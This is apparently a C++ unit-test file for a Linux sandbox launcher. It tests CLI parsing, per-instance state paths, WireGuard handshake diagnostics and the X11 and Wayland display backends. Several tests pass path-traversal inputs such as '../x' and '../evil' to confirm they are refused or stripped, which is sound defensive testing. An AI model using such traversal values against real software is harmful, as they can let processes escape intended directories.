            const std::string name = std::string("Fl Fl ") + (o.name + 2);            // mdoc: .It Fl Fl net Ns = ...
            if (!man.empty()) CHECK(man.find(name + " ") != std::string::npos || man.find(name + "\n") != std::string::npos);
        }
        for (const auto& c : command_specs()) {
            CHECK(c.min_args <= c.max_args && (c.max_args == 0 || !c.words.empty()));
            CHECK(has({""}, c.name));
            const std::string item = std::string(".It Cm ") + c.name;
            if (!man.empty()) CHECK(man.find(item + " ") != std::string::npos || man.find(item + "\n") != std::string::npos);
        }
        CHECK(has({"run", "--net=p"}, "--net=pasta") && has({"run", "--net", "p"}, "pasta") && !has({"run", "--net=p"}, "--net=host"));
        CHECK(!has({"list", "--"}, "--net="));                                        // only what the command takes
        CHECK(has({"run", "--gpu=d"}, "--gpu=default"));
        CHECK(complete({"run", "--cwd=/t"}, u).fallback == Completion::Fallback::Dirs && complete({"run", "--cwd=/t"}, u).prefix == "--cwd=");
        CHECK(complete({"run", "p", "--", "l"}, u).fallback == Completion::Fallback::Command);
        CHECK(complete({"run", "p", ""}, u).candidates.empty());                      // one PROFILE only
        CHECK(complete({"nonsense", ""}, u).candidates.empty() && complete({}, u).candidates.size() == command_specs().size());
    });

    test("cli: option parsing", [] {
        Cli c = parse_args("run", {"-y", "--net=pasta", "--cwd=/proj", "prof", "--", "sh", "-c", "echo --net=host -y"});
        CHECK(c.cmd == "run" && c.yes && c.run.yes);
        CHECK((parse_args("run", {"--gpu=0,1", "p"}).run.gpu == Strings{"0", "1"}));
        CHECK((parse_args("run", {"--gpu=all", "p"}).run.gpu == Strings{"all"}));
        THROWS(Error, parse_args("run", {"--gpu=all,0", "p"}));
        THROWS(Error, parse_args("run", {"--gpu=", "p"}));
        const Cli gp = parse_args("run", {"--gpu", "opencode", "--", "--gpu=all"});
        CHECK((gp.run.gpu == Strings{"default"}) && (gp.pos == Strings{"opencode"}));         // bare: the top GPU; never eats the profile
        CHECK((gp.run.command == Strings{"--gpu=all"}));
        THROWS(Error, parse_args("run", {"--gpu", "--gpu=0", "p"}));
        CHECK(!parse_args("run", {"p"}).run.gpu);
        CHECK(c.run.net == NetMode::Pasta && c.run.cwd == fs::path("/proj"));
        CHECK((c.pos == Strings{"prof"}));
        CHECK((c.run.command == Strings{"sh", "-c", "echo --net=host -y"}));        // after `--` nothing is interpreted
        Cli b = parse_args("run", {"p", "--refresh", "-v"});
        CHECK(b.refresh && b.run.refresh && b.verbose && (b.pos == Strings{"p"}) && b.run.command.empty());
        CHECK(parse_args("libs", {"--check", "debian-12"}).check);
        Cli n = parse_args("print", {"-n", "--no-cwd", "--wg=/x.conf", "p"});
        CHECK(n.run.dry && n.run.no_cwd && n.run.wg_conf == std::string("/x.conf"));
        for (const char* net : {"none", "pasta", "host", "wireguard"}) CHECK(parse_args("run", {std::string("--net=") + net, "p"}).run.net.has_value());
        Cli f = parse_args("run", {"--open=docs/a.md", "--open=/abs/../b.md", "--open=", "p"});
        CHECK(f.run.opens.size() == 2 && f.run.opens[0] == (fs::current_path() / "docs/a.md").string() && f.run.opens[1] == "/b.md");
        CHECK(parse_args("run", {"--open=", "p"}).run.opens.empty());               // what a desktop entry's `--open=%f` is with no file
        Cli br = parse_args("run", {"--bridge=pyroclast:8090", "--bridge", "gw@work:8080", "p"});
        CHECK((br.run.bridges == Strings{"pyroclast:8090", "gw@work:8080"}));
        for (const char* bad : {"", "pyroclast", "pyroclast:0", ":8090", "pyroclast:65536", "pyroclast:", "@work:80", "x@:80", "pyroclast:abc"})
            THROWS(Error, parse_bridge_spec(bad));
        THROWS(Error, parse_args("run", {"--bridge", "p"}));
        THROWS(Error, parse_args("run", {"--bridge=", "p"}));
        THROWS(Error, parse_args("run", {"--bogus", "p"}));
        THROWS(Error, parse_args("run", {"--net=bogus", "p"}));
        CHECK(!handle_meta({"run"}).has_value());                                    // real commands are not meta commands
    });

    test("profile: instances are chosen per run", [] {
        Profile d = parse_profile("[profile]\nname=claude\ncommand=claude\n", "t");
        CHECK(d.instance == "default");                                          // `run claude` => the default instance
        // A profile file describes the app once; the instance is a run choice, not a file property.
        THROWS(ProfileError, parse_profile("[profile]\ninstance=work\n", "t"));
        THROWS(ProfileError, parse_profile("[profile]\nharness=claude\n", "t"));
        validate_profile(parse_profile("[profile]\nname=x\ncommand=sh\n", "t"), true);
    });

    test("profile: load a file, name from the stem", [] {
        char tmpl[] = "/tmp/hf-load-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        write_file(d + "/app.profile", "[profile]\ncommand = app\n", 0644);
        Profile p = load_profile_file(d + "/app.profile");
        CHECK(p.name == "app" && p.instance == "default" && state_label(p) == "app");
        THROWS(Error, load_profile_file(d + "/missing.profile"));
        fs::remove_all(d);
    });

    test("profile: apply_instance and state label", [] {
        Profile p = parse_profile("[profile]\nname=claude\ncommand=claude\n", "t");
        RunOptions o;
        apply_instance(p, o);
        CHECK(p.instance == "default" && state_label(p) == "claude");
        o.instance = "work";
        apply_instance(p, o);
        CHECK(p.instance == "work" && state_label(p) == "claude@work");
        // The name becomes a directory below the profile's state dir and part of the network namespace name.
        for (std::string bad : {std::string("Work"), std::string("a/b"), std::string(), std::string("../x"),
                                std::string("-x"), std::string(33, 'a')}) {
            o.instance = bad;
            THROWS(Error, apply_instance(p, o));
        }
    });

    test("paths: instances", [] {
        User u = fake_user();
        Paths def = make_paths(u, "claude", "alpine-x", "default");
        CHECK(def.state == def.data / "profiles" / "claude" / "instances" / "default");
        CHECK(def.home == def.state / "home" && def.rootfs == def.data / "bundles" / "alpine-x" / "rootfs");
        CHECK(make_paths(u, "claude").state == def.state);                     // instance unset == "default"
        CHECK(make_paths(u, "claude", "", "").state == def.state);
        CHECK(def.state != def.data / "profiles" / "claude");                  // shared profile files never mix with state
        Paths work = make_paths(u, "claude", "alpine-x", "work");
        CHECK(work.home == work.data / "profiles" / "claude" / "instances" / "work" / "home");
        CHECK(work.home != def.home && work.bundle == def.bundle);             // state forked, userland still shared
        THROWS(Error, make_paths(u, "../x"));
        THROWS(Error, make_paths(u, "x", "", "../x"));                         // an instance is never a path
        THROWS(Error, make_paths(u, "x", "", "Work"));
        CHECK(derive_ns_name("claude") == "hf-claude");
        CHECK(derive_ns_name("claude", "default") == "hf-claude");
        CHECK(derive_ns_name("claude", "work") == "hf-claude-work");           // instances never share a netns
        const std::string long_name(60, 'a');
        const std::string ns = derive_ns_name(long_name, long_name);
        CHECK(ns.size() <= 40 && valid_ns_name(ns));
    });

    test("paths: existing instances", [] {
        char tmpl[] = "/tmp/hf-inst-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        CHECK(!fs::exists(d + "/profiles/app"));
        CHECK(list_instances(d, "app").empty());
        fs::create_directories(d + "/profiles/app/instances/default/home");   // the default instance has run
        fs::create_directories(d + "/profiles/app/instances/work/home");
        fs::create_directories(d + "/profiles/app/instances/fun");
        fs::create_directories(d + "/profiles/app/instances/Bad");            // never a name holdfast makes
        write_file(d + "/profiles/app/instances/file", "x");                 // not a state dir
        CHECK((list_instances(d, "app") == Strings{"default", "fun", "work"}));
        fs::remove_all(d + "/profiles/app/instances/default");               // named instances alone: no default
        CHECK((list_instances(d, "app") == Strings{"fun", "work"}));
        fs::remove_all(d);
    });

    test("cli: PROFILE@INSTANCE", [] {
        Cli a = parse_args("run", {"claude@work"});
        CHECK((a.pos == Strings{"claude"}) && a.run.instance == std::string("work"));
        Cli b = parse_args("run", {"--instance=personal", "claude"});
        CHECK((b.pos == Strings{"claude"}) && b.run.instance == std::string("personal"));
        Cli c = parse_args("run", {"/tmp/my dir/claude@x.profile"});        // a path may contain '@'
        CHECK(!c.run.instance && c.pos.size() == 1);
        THROWS(Error, parse_args("run", {"claude@work", "--instance=personal"}));   // say it once
        THROWS(Error, parse_args("run", {"--instance=personal", "claude@work"}));
        THROWS(Error, parse_args("run", {"--instance="}));
        THROWS(Error, parse_args("run", {"claude@"}));
        THROWS(Error, parse_args("run", {"@work"}));
        CHECK((parse_args("libs", {"debian@12"}).pos == Strings{"debian@12"}));   // only a PROFILE is split
        Cli p = parse_args("path", {"waterfox@fun"});
        CHECK((p.pos == Strings{"waterfox"}) && p.run.instance == std::string("fun"));
        CHECK((parse_args("list", {"bundle"}).pos == Strings{"bundle"}));
    });

    test("toolimg: the shared squashfs tool layer", [] {
        auto ok = [](const auto& f) { try { f(); return true; } catch (...) { return false; } };
#ifdef HOLDFAST_SQUASHFS
        CHECK(toolimg_enabled());
#else
        CHECK(!toolimg_enabled());
#endif
        // a local run-recipe declaring tool dirs is shareable; a `packages` recipe or a run-recipe without tool dirs is not
        Profile r = parse_profile("[profile]\nname=t\nmode=bundle\nos=alpine-x\ncommand=sh\n[recipes]\nuse = r p\n", "t");
        Recipe run = parse_recipe("[recipe]\nos = alpine-x\nshared = no\ntool = .local/bin\n[build]\nrun = echo hi\n[network]\nmode = pasta\n", "o", "r");
        Recipe run2 = parse_recipe("[recipe]\nos = alpine-x\nshared = no\n[build]\nrun = echo hi\n[network]\nmode = pasta\n", "o", "r2");
        Recipe pkg = parse_recipe("[recipe]\nos = alpine-x\nshared = no\npackages = x\n[network]\nmode = pasta\n", "o", "p");
        CHECK(is_tool_recipe(run) && !is_tool_recipe(run2) && !is_tool_recipe(pkg));
        r.recipes = {run, run2, pkg};
        CHECK(has_tool_recipes(r));
        r.recipes = {run2, pkg};
        CHECK(!has_tool_recipes(r));                                             // nothing declares tool dirs
        r.recipes = {run, pkg};
        CHECK((tool_dirs(r) == Strings{".local/bin"}));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alpine-x\nshared = no\ntool = /abs\n[build]\nrun = x\n", "o", "b"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alpine-x\nshared = no\ntool = ../x\n[build]\nrun = x\n", "o", "b"));
        User u = fake_user();
        Paths paths = make_paths(u, "t", "alpine-x");
        CHECK(tool_image_path(paths, "t") == paths.data / "profiles" / "t" / "tool.squashfs");
#ifdef HOLDFAST_SQUASHFS
        // a named instance without the shared image is refused (fail closed); default and no-tool profiles are not
        char tmpl[] = "/tmp/hf-tool-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        paths.data = d;
        THROWS(Error, require_tool_image(paths, "t", "work", true));
        CHECK(ok([&] { require_tool_image(paths, "t", "default", true); }));
        CHECK(ok([&] { require_tool_image(paths, "t", "work", false); }));
        make_private_dir(tool_image_path(paths, "t").parent_path());
        write_file(tool_image_path(paths, "t"), "", 0600);
        CHECK(ok([&] { require_tool_image(paths, "t", "work", true); }));
        fs::remove_all(d);
#else
        CHECK(ok([&] { require_tool_image(make_paths(u, "t", "alpine-x"), "t", "work", true); }));   // no-op build
#endif
    });

    test("plan: a named instance ro-binds the declared tool dirs from the shared image", [] {
        char tmpl[] = "/tmp/hf-plan3-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        Profile p = parse_profile("[profile]\nname=b\nmode=bundle\ncommand=sh\nos=alpine-x\n", "t");
        PlanCtx c; c.user = u; c.paths = make_paths(u, "b", "alpine-x");
        c.paths.data = d + "/data"; c.paths.home = d + "/data/home"; c.paths.state = d + "/data/profiles/b";
        c.paths.rootfs = d + "/rootfs"; c.paths.bundle = d + "/rootfs";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        fs::create_directories(c.paths.rootfs / "usr/bin"); fs::create_directories(c.paths.rootfs / "etc/ssl");
        fs::create_symlink("usr/bin", c.paths.rootfs / "bin");
        c.tool_mnt = c.session / "tool"; c.tool_dirs = {".local/bin", "go"}; fs::create_directories(c.tool_mnt);
        Strings a = build_plan(p, c).b.args();
        CHECK(has_seq(a, {"--ro-bind", (c.session / "tool" / ".local/bin").string(), "/home/sandbox/.local/bin"}));
        CHECK(has_seq(a, {"--ro-bind", (c.session / "tool" / "go").string(), "/home/sandbox/go"}));
        fs::remove_all(d);
    });

    test("wireguard: handshake diagnosis", [] {
        const std::string fwd =
            "Chain FORWARD (policy DROP 0 packets, 0 bytes)\n"
            "num      pkts      bytes target     prot opt in     out     source               destination\n"
            "1           3        252 ACCEPT     udp  --  hfh135 *       10.200.135.2         198.51.100.7         udp dpt:2049 /* holdfast:hf-x */\n"
            "2           0          0 ACCEPT     udp  --  *      hfh135  198.51.100.7         10.200.135.2         udp spt:2049 ctstate RELATED,ESTABLISHED /* holdfast:hf-x */\n"
            "3           7          9 DROP       0    --  hfh135 *       0.0.0.0/0            0.0.0.0/0            /* holdfast:hf-x */\n";
        CHECK(iptables_hits(fwd, "ACCEPT", "hfh135", "*") == 3);
        CHECK(iptables_hits(fwd, "ACCEPT", "*", "hfh135") == 0);
        CHECK(iptables_hits(fwd, "DROP", "hfh135", "*") == 7);
        CHECK(iptables_hits(fwd, "ACCEPT", "nope", "*") == -1);                          // no such rule
        CHECK(iptables_hits("", "ACCEPT", "*", "*") == -1);
        CHECK(has_nft_forward_drop("table inet filter {\n\tchain forward {\n\t\ttype filter hook forward priority filter; policy drop;\n\t}\n}\n"));
        CHECK(!has_nft_forward_drop("hook forward priority filter; policy accept;\nhook input priority filter; policy drop;\n"));
        CHECK(wg_transfer_rx("XDU6Syq1DY82IMatsHV0x/TAtbLiRwh/SdFCXlEn40c=\t0\t444\n") == 0);             // the real failing run
        CHECK(wg_transfer_rx("KEY\t1234\t99") == 1234);
        CHECK(wg_transfer_rx("") == -1 && wg_transfer_rx("garbage") == -1 && wg_transfer_rx("KEY\tx\ty") == -1);
        CHECK(config_has_preshared_key("[Peer]\nPublicKey = a\nPresharedKey = b\n") && config_has_preshared_key("  presharedkey=b\n"));
        CHECK(!config_has_preshared_key("[Peer]\nPublicKey = a\n# PresharedKey = b\n"));

        auto why = [](const HandshakeTrail& t) { return explain_handshake_failure(t, "hfh135", "198.51.100.7", 2049); };
        auto has = [](const std::string& s, const char* part) { return s.find(part) != std::string::npos; };
        HandshakeTrail t;
        t.sent = 4; t.forwarded = 0; t.replies = 0; t.delivered = 0;                      // dies at the host's forward hook
        CHECK(has(why(t), "never reach holdfast's FORWARD rule") && !has(why(t), "nft insert rule"));
        t.nft_forward_drop = true;                                                        // ... and an nftables drop chain exists
        CHECK(has(why(t), "nft insert rule inet filter forward iifname \"hfh*\" ip daddr 198.51.100.7 udp dport 2049 accept"));
        CHECK(has(why(t), "oifname \"hfh*\" ct state established,related accept"));
        t.forwarded = 4;                                                                  // left the machine, nothing came back
        CHECK(has(why(t), "nothing came back") && has(why(t), "198.51.100.7:2049"));
        t.replies = 4;                                                                    // came back to the host, not into the namespace
        CHECK(has(why(t), "not the namespace") && has(why(t), "rp_filter"));
        t.delivered = 4;                                                                  // delivered, yet no handshake
        CHECK(has(why(t), "stale") && !has(why(t), "accepted none"));                    // wg's own rx unknown: generic advice
        t.wg_rx_bytes = 0;                                                                // WireGuard itself accepted nothing: the user's real case
        t.config_has_psk = 1;
        CHECK(has(why(t), "accepted none of them") && has(why(t), "has received 0 bytes") && has(why(t), "this config has a PresharedKey line"));
        CHECK(has(why(t), "tcpdump -ni hfn135 -vv udp"));                                 // the exact capture command, interface derived
        t.config_has_psk = 0;
        CHECK(has(why(t), "NO PresharedKey line"));
        t.wg_rx_bytes = 512;                                                              // it did receive data: no "discarded" claim
        CHECK(!has(why(t), "accepted none") && has(why(t), "WireGuard has received data"));
        t.sent = 0;
        CHECK(has(why(t), "never sent a handshake"));
        t.sent = -1;
        CHECK(has(why(t), "could not be read"));
        CHECK(has(why(t), "sent from the namespace") && has(why(t), "?"));                // unreadable counters print as ?
    });

    test("shipped data files all parse", [] {
        if (!fs::is_directory("data/profile")) return;                                    // only when run from the repository root
        auto each = [](const char* dir, const std::function<void(const std::string&, const std::string&, const std::string&)>& parse) {
            for (const auto& e : fs::directory_iterator(dir)) {
                if (e.path().extension() != ".profile") continue;
                try { parse(read_file(e.path()), e.path().string(), e.path().stem().string()); }
                catch (const Error& ex) { CHECK(!"shipped file must parse"); std::printf("  %s: %s\n", e.path().c_str(), ex.what()); }
            }
        };
        each("data/profile", [](const std::string& t, const std::string& o, const std::string&) { parse_profile(t, o); });
        each("data/lib", [](const std::string& t, const std::string& o, const std::string& n) { parse_lib(t, o, n); });
        each("data/os", [](const std::string& t, const std::string& o, const std::string& n) { parse_os(t, o, n); });
        each("data/recipe", [](const std::string& t, const std::string& o, const std::string& n) {
            Recipe r = parse_recipe(t, o, n);
            if (!r.files.empty()) CHECK(load_recipe(n, {"data"}).assets.size() == r.files.size());   // assets exist and load
        });
        each("data/display", [](const std::string& t, const std::string& o, const std::string& n) { parse_display(t, o, n); });
        for (const auto& e : fs::directory_iterator("data/profile")) {                    // every `use =` names a file that ships
            if (e.path().extension() != ".profile") continue;
            Profile q = parse_profile(read_file(e.path()), e.path().string());
            if (!q.display_use.empty()) CHECK(fs::exists("data/display/" + q.display_use + ".profile"));
        }
        for (const auto& e : fs::directory_iterator("data/profile")) {                    // bundle profiles: os and deps agree
            if (e.path().extension() != ".profile") continue;
            Profile q = parse_profile(read_file(e.path()), e.path().string());
            if (q.root != RootMode::Bundle) continue;
            try { resolve_profile_data(q, {"data"}); validate_profile(q, false); }
            catch (const Error& ex) { CHECK(!"shipped profile must resolve"); std::printf("  %s: %s\n", e.path().c_str(), ex.what()); }
        }
        Profile lw = parse_profile(read_file("data/profile/librewolf-vpn.profile"), "librewolf-vpn");
        CHECK(lw.disable_userns);                                                         // the browser never gets nested user namespaces
        Profile sq = parse_profile(read_file("data/profile/strata-qwen4.profile"), "strata-qwen4");
        resolve_profile_data(sq, {"data"});                                               // resolves its shared recipe + debian-13-python
        validate_profile(sq, false);
        CHECK(sq.gpu == GpuMode::Amdgpu && sq.recipes.size() == 1 && sq.recipes[0].name == "qwen4-35b-a3b" && sq.recipes[0].shared);
    });

    test("doctor: feature evaluation", [] {
        auto find = [](const std::vector<FeatureStatus>& v, const std::string& name) {
            for (const auto& f : v) if (f.name == name) return f;
            return FeatureStatus{};
        };
        const std::set<std::string> some = {"pasta", "nft", "curl", "tar", "gzip", "sha256sum", "wl-copy"};
        auto fs_ = evaluate_features([&](const std::string& t) { return some.count(t) != 0; });
        CHECK(find(fs_, "net = pasta").ready());
        CHECK(find(fs_, "bundle profiles").ready());
        CHECK(find(fs_, "clipboard = out").ready());                                       // "xclip|wl-copy": either one is enough
        FeatureStatus vpn = find(fs_, "net = wireguard");
        CHECK(!vpn.ready() && std::find(vpn.missing.begin(), vpn.missing.end(), "wg-quick") != vpn.missing.end());
        CHECK(std::find(vpn.missing.begin(), vpn.missing.end(), "ip6tables") == vpn.missing.end());   // optional tools never block
        CHECK(std::find(vpn.missing_optional.begin(), vpn.missing_optional.end(), "ip6tables") != vpn.missing_optional.end());
        CHECK(!find(fs_, "display = x11 nested").ready());
        auto none = evaluate_features([](const std::string&) { return false; });
        CHECK(none.size() == fs_.size());
        FeatureStatus clip = find(none, "clipboard = out");
        CHECK(!clip.ready() && clip.missing == Strings{"xclip|wl-copy"});
        FeatureStatus bundle = find(none, "bundle profiles");
        CHECK(bundle.missing.size() == 5 && bundle.missing[0] == "pasta");                 // pasta is listed once, first
        auto all = evaluate_features([](const std::string&) { return true; });
        for (const auto& f : all) CHECK(f.ready() && f.missing_optional.empty());
    });

    test("--debug: a shell in the exact sandbox", [] {
        CHECK(parse_args("run", {"--debug", "p"}).run.debug);
        CHECK(!parse_args("run", {"p"}).run.debug);
        auto host = [](const std::string& bins) { return parse_profile("[profile]\nname=t\ncommand=nvim\n[bin]\nallow = " + bins + "\n", "t"); };
        CHECK((debug_shell(host("nvim bash sh git")) == Strings{"bash"}));                  // bash preferred
        CHECK((debug_shell(host("nvim sh")) == Strings{"sh"}));                             // else sh
        CHECK((debug_shell(host("nvim sh=/usr/bin/dash")) == Strings{"sh"}));               // name=/path tokens count
        THROWS(Error, debug_shell(host("nvim git")));                                       // never adds a binary to the sandbox
        THROWS(Error, debug_shell(host("bashful")));                                        // exact names only
        Profile b = parse_profile("[profile]\nname=t\nmode=bundle\ncommand=lazygit\n", "t");
        Strings s = debug_shell(b);
        CHECK(s.size() == 3 && s[0] == "/bin/sh" && s[1] == "-c" && s[2].find("exec bash") != std::string::npos && s[2].find("exec sh") != std::string::npos);
    });

    test("style: colour is off on request", [] {
        setenv("NO_COLOR", "1", 1);
        Style off = style_for(stdout);
        CHECK(std::string(off.b).empty() && std::string(off.r).empty() && std::string(off.g).empty() && std::string(off.x).empty());
        unsetenv("NO_COLOR");
    });

    // A sandbox profile that uses a display file with the given [display] body; `allow` is the profile's consent line.
    auto with_display = [](const std::string& disp, const std::string& allow = "", const std::string& bins = "sh") {
        Profile p = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = " + bins + "\n[display]\nuse = d\n" + allow, "t");
        p.display = parse_display("[display]\n" + disp + "\n", "d.profile", "d");
        return p;
    };

    test("display: the sandbox profile only names a display; the display file says what it is", [&] {
        Profile u = parse_profile("[profile]\nname=t\ncommand=sh\n[display]\nuse = x11-xephyr-i3\nallow_host = yes\n", "t");
        CHECK(u.display_use == "x11-xephyr-i3" && u.allow_host_display && !u.display);   // filled by resolve_profile_data
        for (const char* k : {"protocol = x11", "mode = nested", "size = 800x600", "wm = i3", "xauth = no", "allow_host_x11 = yes", "allow_host_wayland = yes"})
            THROWS(ProfileError, parse_profile(std::string("[profile]\nname=t\ncommand=sh\n[display]\n") + k + "\n", "t"));   // moved out of profiles
        THROWS(ProfileError, parse_profile("[profile]\nname=t\ncommand=sh\n[display]\nuse = ../x\n", "t"));

        DisplayDef x = parse_display("[display]\nserver = xephyr\nsize = 800x600\nwm = i3\n", "o", "d");
        CHECK(x.mode == DisplayMode::Nested && x.protocol == DisplayProtocol::X11 && x.size == "800x600" && x.wm == "i3" && x.xauth);
        DisplayDef h = parse_display("[display]\nserver = host\n", "o", "d");
        CHECK(h.mode == DisplayMode::Host);
        DisplayDef a = parse_display("[display]\nserver = auto\nsize = 800x600\nwm = i3\n", "o", "d");
        CHECK(a.mode == DisplayMode::Auto && a.size == "800x600" && a.wm == "i3");         // X11 fields configure its fallback
        THROWS(ProfileError, parse_display("[display]\nserver = auto\nsize = huge\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\n", "o", "d"));                           // server is required
        THROWS(ProfileError, parse_display("[display]\nserver = gopher\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\nprotocol = x11\nserver = xephyr\n", "o", "d"));   // no separate protocol/mode any more
        THROWS(ProfileError, parse_display("[display]\nserver = xephyr\nsize = huge\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\nserver = host\nwm = i3\n", "o", "d"));  // Xephyr settings on a host session
        THROWS(ProfileError, parse_display("[display]\nserver = host\nsize = 800x600\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\nserver = host\nxauth = no\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\nserver = xephyr\nbogus = 1\n", "o", "d"));
        THROWS(ProfileError, parse_display("[display]\nname = other\nserver = host\n", "o", "d"));  // must match the file name
    });

    test("display: validation (consent stays in the sandbox profile)", [&] {
        display::validate(with_display("server = xephyr\nsize = 800x600\nwm = i3"));         // sh is in [bin] allow
        THROWS(ProfileError, display::validate(with_display("server = xephyr\nwm = i3", "", "ls")));   // wm runs through `sh -c`
        THROWS(ProfileError, display::validate(with_display("server = host")));              // your real session needs consent
        display::validate(with_display("server = host", "allow_host = yes\n"));
        THROWS(ProfileError, display::validate(with_display("server = xephyr", "allow_host = yes\n")));   // consent for something that is not shared
        Profile none = parse_profile("[profile]\nname=t\ncommand=sh\n[display]\nallow_host = yes\n", "t");
        THROWS(ProfileError, display::validate(none));                                       // no display to consent for
        // `host` follows the session: Wayland when WAYLAND_DISPLAY is set, else X11
        setenv("WAYLAND_DISPLAY", "wayland-test", 1);
        CHECK(display::effective_protocol(parse_display("[display]\nserver = host\n", "o", "d")) == DisplayProtocol::Wayland);
        CHECK(display::effective_protocol(parse_display("[display]\nserver = xephyr\n", "o", "d")) == DisplayProtocol::X11);   // always
        CHECK(display::effective_protocol(parse_display("[display]\nserver = auto\n", "o", "d")) == DisplayProtocol::Wayland);
        CHECK(display::effective_mode(parse_display("[display]\nserver = auto\n", "o", "d")) == DisplayMode::Host);           // real compositor
        CHECK(display::effective_mode(parse_display("[display]\nserver = host\n", "o", "d")) == DisplayMode::Host);
        CHECK(display::effective_mode(parse_display("[display]\nserver = xephyr\n", "o", "d")) == DisplayMode::Nested);
        THROWS(ProfileError, display::validate(with_display("server = auto\nwm = i3")));        // Wayland host needs consent
        display::validate(with_display("server = auto\nwm = i3", "allow_host = yes\n"));
        unsetenv("WAYLAND_DISPLAY");
        CHECK(display::effective_protocol(parse_display("[display]\nserver = host\n", "o", "d")) == DisplayProtocol::X11);
        CHECK(display::effective_protocol(parse_display("[display]\nserver = auto\n", "o", "d")) == DisplayProtocol::X11);
        CHECK(display::effective_mode(parse_display("[display]\nserver = auto\n", "o", "d")) == DisplayMode::Nested);         // private Xephyr
        display::validate(with_display("server = auto\nwm = i3", "allow_host = yes\n"));      // consent is for the Wayland branch
        THROWS(ProfileError, display::validate(with_display("server = auto\nwm = i3", "", "ls")));   // the X11 branch runs `sh -c`
    });

    test("display: backends describe themselves as plain data", [&] {
        User u = fake_user();
        auto find_env = [](const display::Setup& s, const std::string& k) -> std::string {
            for (const auto& [n, v] : s.env) if (n == k) return v;
            return "<unset>";
        };
        Profile none = parse_profile("[profile]\nname=t\ncommand=sh\n", "t");
        CHECK(display::open(none, u, "/tmp", true) == nullptr);

        Profile nested = with_display("server = xephyr\nwm = i3");
        auto xb = display::open(nested, u, "/tmp/sess", true);
        const display::Setup& xs = xb->setup();
        CHECK(xs.backend == "x11-nested" && xs.background == "i3");
        CHECK(find_env(xs, "DISPLAY") == ":90" && find_env(xs, "XAUTHORITY") == "/tmp/.Xauthority");
        CHECK(xs.binds.size() == 2 && xs.binds[0].rw && !xs.binds[1].rw && xs.binds[1].sandbox == "/tmp/.Xauthority");   // socket rw, cookie ro
        Profile noauth = with_display("server = xephyr\nxauth = no");
        CHECK(find_env(display::open(noauth, u, "/tmp/sess", true)->setup(), "XAUTHORITY") == "<unset>");

        setenv("WAYLAND_DISPLAY", "wayland-test", 1);
        setenv("XDG_RUNTIME_DIR", "/run/user/1000", 1);
        Profile wl = with_display("server = host", "allow_host = yes\n");
        auto wb = display::open(wl, u, "/tmp/sess", true);
        const display::Setup& ws = wb->setup();
        CHECK(ws.backend == "wayland-host" && ws.background.empty());                      // no window manager to start
        CHECK(find_env(ws, "WAYLAND_DISPLAY") == "wayland-test" && find_env(ws, "DISPLAY") == "<unset>" && find_env(ws, "XAUTHORITY") == "<unset>");
        CHECK(find_env(ws, "XDG_SESSION_TYPE") == "wayland");                             // Electron picks Wayland from this
        CHECK(find_env(ws, "MOZ_ENABLE_WAYLAND") == "1");                                 // Firefox-family: native Wayland, not XWayland
        const auto sock = std::find_if(ws.binds.begin(), ws.binds.end(), [](const display::Bind& b) { return b.rw; });
        CHECK(sock != ws.binds.end() && sock->host == "/run/user/1000/wayland-test" && sock->sandbox == "/run/user/1000/wayland-test");
        for (const auto& d : display::xkb_data_dirs(RootMode::Host))
            CHECK(std::any_of(ws.binds.begin(), ws.binds.end(), [&](const display::Bind& b) { return !b.rw && b.host == d && b.sandbox == d; }));
        Profile autod = with_display("server = auto\nwm = i3", "allow_host = yes\n");
        CHECK(display::open(autod, u, "/tmp/sess", true)->setup().backend == "wayland-host");   // auto picks Wayland when present
        setenv("WAYLAND_DISPLAY", "../evil", 1);                                          // a name with a path component is taken as a path
        CHECK(display::open(wl, u, "/tmp/sess", true)->setup().env[0].second == "evil");
        setenv("WAYLAND_DISPLAY", "bad name", 1);
        THROWS(Error, display::open(wl, u, "/tmp/sess", true));                           // spaces: refuse instead of passing it on
        unsetenv("WAYLAND_DISPLAY");
        unsetenv("XDG_RUNTIME_DIR");
        CHECK(display::open(autod, u, "/tmp/sess", true)->setup().backend == "x11-nested");   // and stays private on X11
        Profile nohost = with_display("server = host");
        THROWS(ProfileError, display::open(nohost, u, "/tmp/sess", true));                // open() never skips the consent check
    });

    test("display: Wayland binds the XKB data a client compiles its keymap from", [] {
        char tmpl[] = "/tmp/hf-xkb-XXXXXX";
        std::string d = mkdtemp(tmpl);
        CHECK(display::xkb_data_dirs(RootMode::Host, d).empty());
        fs::create_directories(d + "/usr/share/X11/xkb");
        CHECK((display::xkb_data_dirs(RootMode::Host, d) == Strings{"/usr/share/X11/xkb"}));
        fs::create_directories(d + "/usr/share/xkeyboard-config-2");
        CHECK(display::xkb_data_dirs(RootMode::Host, d).size() == 2);                    // old and new xkeyboard-config locations
        fs::create_directories(d + "/etc/xkb");
        CHECK(display::xkb_data_dirs(RootMode::Host, d).size() == 3);                    // plus local overrides
        CHECK(display::xkb_data_dirs(RootMode::Bundle, d).empty());     // bundles ship their own; their /usr is read-only
        fs::remove_all(d);
    });

    test("plan: the display layer is protocol-neutral (Wayland gets no DISPLAY, a background command only if given)", [] {
        char tmpl[] = "/tmp/hf-plan-wl-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        Profile p = parse_profile("[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n[fs]\nlibs=full\n[home]\nuser=box\n", "t");
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        display::Setup wl;
        wl.backend = "wayland-host";
        wl.binds.push_back({"/run/user/1000/wayland-0", "/run/user/1000/wayland-0", true});
